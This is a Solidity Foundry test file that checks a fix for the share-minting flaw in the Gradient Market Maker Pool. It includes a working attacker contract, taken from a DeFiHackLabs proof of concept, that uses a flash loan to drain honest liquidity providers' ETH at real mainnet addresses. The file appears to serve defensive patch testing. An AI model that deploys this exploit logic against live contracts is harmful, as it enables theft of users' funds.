// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Gradient Market Maker Pool (June 2025) mixed-unit share mint.
//
// The fix (patch/fix.diff): provideLiquidity() values the deposited tokens in wei at the
// Uniswap reserves it already reads, and mints LP shares against the pool's ETH value
// (totalEth + totalToken at the same price) instead of `tokenAmount + msg.value` over the
// mixed-unit `totalLiquidity`. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/...) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-06-GradientMakerPool_exp --match-path test/GradientMakerPool_patch.sol -vv

interface IGradientPool {
    function provideLiquidity(address token, uint256 tokenAmount, uint256 minTokenAmount) external payable;
    function withdrawLiquidity(address token, uint256 shares) external;
    function getReserves(address token) external view returns (uint256 reserveETH, uint256 reserveToken);
    function pools(address token)
        external
        view
        returns (
            uint256 totalEth,
            uint256 totalToken,
            uint256 totalLiquidity,
            uint256 totalLPShares,
            uint256 accRewardPerShare,
            uint256 rewardBalance,
            address uniswapPair
        );
    function getUserLPShares(address token, address user) external view returns (uint256);
}

interface IMorphoFlash {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IWETH9 {
    function deposit() external payable;
    function withdraw(uint256) external;
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface IERC20Min {
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

interface IRouterV2 {
    function swapTokensForExactTokens(
        uint256 amountOut,
        uint256 amountInMax,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
    function swapETHForExactTokens(uint256 amountOut, address[] calldata path, address to, uint256 deadline)
        external
        payable
        returns (uint256[] memory amounts);
}

IGradientPool constant POOL = IGradientPool(0x37Ea5f691bCe8459C66fFceeb9cf34ffa32fdadC);
IMorphoFlash constant MORPHO = IMorphoFlash(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
IWETH9 constant WETH = IWETH9(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IRouterV2 constant ROUTER = IRouterV2(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
IERC20Min constant GRAY = IERC20Min(0xa776A95223C500E81Cb0937B291140fF550ac3E4);

/// The DeFiHackLabs attack from test/GradientMakerPool_exp.sol (testExploit + onMorphoFlashLoan),
/// moved into its own contract with the same constants and call order.
contract GradientAttacker {
    uint256 private constant BORROW_AMOUNT = 3 ether;
    uint256 private constant WETH_WITHDRAW_AMOUNT = 1 ether;
    uint256 private constant SWAP_AMOUNT_OUT = 1000 ether;
    uint256 private constant SWAP_AMOUNT_IN_MAX = 1000 ether;
    uint256 private constant LIQUIDITY_AMOUNT = 950 ether;
    uint256 private constant WITHDRAW_SHARES = 10000;
    uint256 private constant WETH_DEPOSIT_AMOUNT = 4.010899131704627093 ether;
    uint256 private constant DEADLINE = 1750657343;
    uint256 private constant ETH_LIQUIDITY_VALUE = 632090074270700494;

    function run() external {
        MORPHO.flashLoan(address(WETH), BORROW_AMOUNT, "");
    }

    function onMorphoFlashLoan(uint256, bytes calldata) external {
        WETH.approve(address(MORPHO), BORROW_AMOUNT);
        WETH.withdraw(WETH_WITHDRAW_AMOUNT);
        WETH.approve(address(ROUTER), WETH_WITHDRAW_AMOUNT);
        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(GRAY);
        ROUTER.swapTokensForExactTokens(SWAP_AMOUNT_OUT, SWAP_AMOUNT_IN_MAX, path, address(this), DEADLINE);
        GRAY.approve(address(POOL), type(uint256).max);
        POOL.provideLiquidity{value: ETH_LIQUIDITY_VALUE}(address(GRAY), LIQUIDITY_AMOUNT, 0);
        POOL.withdrawLiquidity(address(GRAY), WITHDRAW_SHARES);
        WETH.deposit{value: WETH_DEPOSIT_AMOUNT}();
    }

    receive() external payable {}
}

contract GradientMakerPoolPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x37ea5f691bce8459c66ffceeb9cf34ffa32fdadc.hex";
    uint256 constant SEED = 0.2 ether; // the PoC's attacker starts with 0.2 WETH

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 22_765_113);
        vm.label(address(POOL), "GradientMarketMakerPool");
        vm.label(address(GRAY), "GRAY");
    }

    function _applyPatch() internal {
        vm.etch(address(POOL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (GradientAttacker attacker) {
        attacker = new GradientAttacker{salt: bytes32(uint256(0x6ad1))}();
        deal(address(WETH), address(attacker), SEED);
    }

    function _poolEth() internal view returns (uint256 totalEth) {
        (totalEth,,,,,,) = POOL.pools(address(GRAY));
    }

    function _ethValue(uint256 ethAmt, uint256 tokenAmt) internal view returns (uint256) {
        (uint256 rE, uint256 rT) = POOL.getReserves(address(GRAY));
        return ethAmt + (tokenAmt * rE) / rT;
    }

    /// Buy `tokenAmount` GRAY with ETH and deposit it with the matching ETH, as an honest LP would.
    function _provide(address who, uint256 tokenAmount) internal returns (uint256 ethIn) {
        vm.deal(who, 10 ether);
        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(GRAY);
        vm.startPrank(who);
        // GRAY charges a buy tax on transfers out of its pair (the PoC buys 1000 and gets 950),
        // so buy a little more than needed; the pool transfer itself is untaxed.
        ROUTER.swapETHForExactTokens{value: 5 ether}((tokenAmount * 10_000) / 9_000, path, who, block.timestamp);
        (uint256 rE, uint256 rT) = POOL.getReserves(address(GRAY));
        ethIn = (tokenAmount * rE) / rT + 1; // the ratio the pool's own check expects
        GRAY.approve(address(POOL), tokenAmount);
        POOL.provideLiquidity{value: ethIn}(address(GRAY), tokenAmount, 0);
        vm.stopPrank();
    }

    /// Control: the unpatched pool is drained by the PoC's attack (same fork block).
    function test_vulnerable_exploitDrainsPool() public {
        GradientAttacker attacker = _newAttacker();
        uint256 poolBefore = address(POOL).balance;
        attacker.run();
        uint256 profit = WETH.balanceOf(address(attacker)) - SEED;
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool ETH lost", poolBefore - address(POOL).balance, 18);
        assertGt(profit, 2.3 ether, "vulnerable pool should be drained");
        assertGt(poolBefore - address(POOL).balance, 3 ether, "honest LP ETH leaves the pool");
    }

    /// Patched: the same attack reverts (the pool pays back about what was put in, so the
    /// PoC cannot re-wrap the 4.0109 ETH it needs) and the pool keeps its ETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        GradientAttacker attacker = _newAttacker();
        uint256 poolBefore = address(POOL).balance;
        uint256 poolEthBefore = _poolEth();
        vm.expectRevert(bytes(""));
        attacker.run();
        emit log_named_decimal_uint("patched: pool ETH balance before", poolBefore, 18);
        emit log_named_decimal_uint("patched: pool ETH balance after", address(POOL).balance, 18);
        assertEq(address(POOL).balance, poolBefore, "pool ETH untouched");
        assertEq(_poolEth(), poolEthBefore, "pool accounting untouched");
        assertEq(WETH.balanceOf(address(attacker)), SEED, "attacker gains nothing");
    }

    /// Patched: the attack's deposit/withdraw step on its own (no fixed re-wrap amount)
    /// returns no more ETH value than was deposited, so nothing is taken from the honest LPs.
    function test_patched_attackDepositWithdrawIsValueNeutral() public {
        _applyPatch();
        address mallory = makeAddr("mallory");
        uint256 ethIn = _provide(mallory, 950 ether);
        uint256 valueIn = _ethValue(ethIn, 950 ether);
        uint256 shares = POOL.getUserLPShares(address(GRAY), mallory);
        (,,, uint256 totalShares,,,) = POOL.pools(address(GRAY));

        uint256 ethBefore = mallory.balance;
        uint256 grayBefore = GRAY.balanceOf(mallory);
        vm.prank(mallory);
        POOL.withdrawLiquidity(address(GRAY), 10000);
        uint256 ethOut = mallory.balance - ethBefore;
        uint256 grayOut = GRAY.balanceOf(mallory) - grayBefore;
        uint256 valueOut = _ethValue(ethOut, grayOut);

        emit log_named_decimal_uint("patched: shares minted for 950 GRAY", shares, 18);
        emit log_named_decimal_uint("patched: share of pool (bps)", (shares * 10000) / totalShares, 0);
        emit log_named_decimal_uint("patched: ETH in", ethIn, 18);
        emit log_named_decimal_uint("patched: ETH out", ethOut, 18);
        emit log_named_decimal_uint("patched: GRAY out", grayOut, 18);
        emit log_named_decimal_uint("patched: value in (ETH)", valueIn, 18);
        emit log_named_decimal_uint("patched: value out (ETH)", valueOut, 18);
        assertLe(valueOut, valueIn, "no value extracted from the pool");
        assertGe(valueOut, (valueIn * 999) / 1000, "depositor gets its value back");
        assertLt(ethOut, 1.1 ether, "far from the 3.64 ETH of the vulnerable run");
    }

    /// Patched: an honest LP can still deposit, withdraw half, then the rest, at fair value.
    function test_patched_honestLiquidityProviderRoundTrip() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 ethIn = _provide(alice, 300 ether);
        uint256 valueIn = _ethValue(ethIn, 300 ether);
        uint256 shares = POOL.getUserLPShares(address(GRAY), alice);
        assertGt(shares, 0, "shares minted");

        uint256 ethBefore = alice.balance;
        uint256 grayBefore = GRAY.balanceOf(alice);
        vm.prank(alice);
        POOL.withdrawLiquidity(address(GRAY), 5000);
        assertApproxEqAbs(POOL.getUserLPShares(address(GRAY), alice), shares - shares / 2, 1, "half burned");
        vm.prank(alice);
        POOL.withdrawLiquidity(address(GRAY), 10000);
        assertEq(POOL.getUserLPShares(address(GRAY), alice), 0, "all shares burned");

        uint256 valueOut = _ethValue(alice.balance - ethBefore, GRAY.balanceOf(alice) - grayBefore);
        emit log_named_decimal_uint("honest LP: value in (ETH)", valueIn, 18);
        emit log_named_decimal_uint("honest LP: value out (ETH)", valueOut, 18);
        assertApproxEqRel(valueOut, valueIn, 0.001e18, "honest LP gets its value back");
    }
}
